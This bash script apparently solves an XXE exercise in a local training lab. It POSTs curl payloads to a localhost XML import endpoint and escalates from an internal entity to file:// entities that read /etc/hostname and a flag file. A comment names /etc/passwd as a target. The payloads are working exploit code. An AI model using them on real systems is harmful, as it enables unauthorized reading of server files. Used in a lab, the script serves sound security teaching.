#!/usr/bin/env bash
# 22 XXE from a Kali terminal: POST XML with curl --data-binary; first an internal entity, then file://.
set -eu            # (no pipefail: `cmd | head` would abort on SIGPIPE)
U=http://localhost:5000/xml/import
F=$(cd ../secret && pwd)/xxe_flag.txt          # in a real challenge: /etc/passwd, /flag, the app's path from errors
curl -s --data-binary '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY t "expanded!">]><items><name>&t;</name></items>' $U; echo
curl -s --data-binary '<?xml version="1.0"?><!DOCTYPE d [<!ENTITY x SYSTEM "file:///etc/hostname">]><items><name>&x;</name></items>' $U; echo
curl -s --data-binary "<?xml version=\"1.0\"?><!DOCTYPE d [<!ENTITY x SYSTEM \"file://$F\">]><items><name>&x;</name></items>" $U | tee /tmp/wk/w22; echo
echo "[+] FLAG: $(grep -ao 'FLAG{[^}]*}' /tmp/wk/w22 | head -1)"
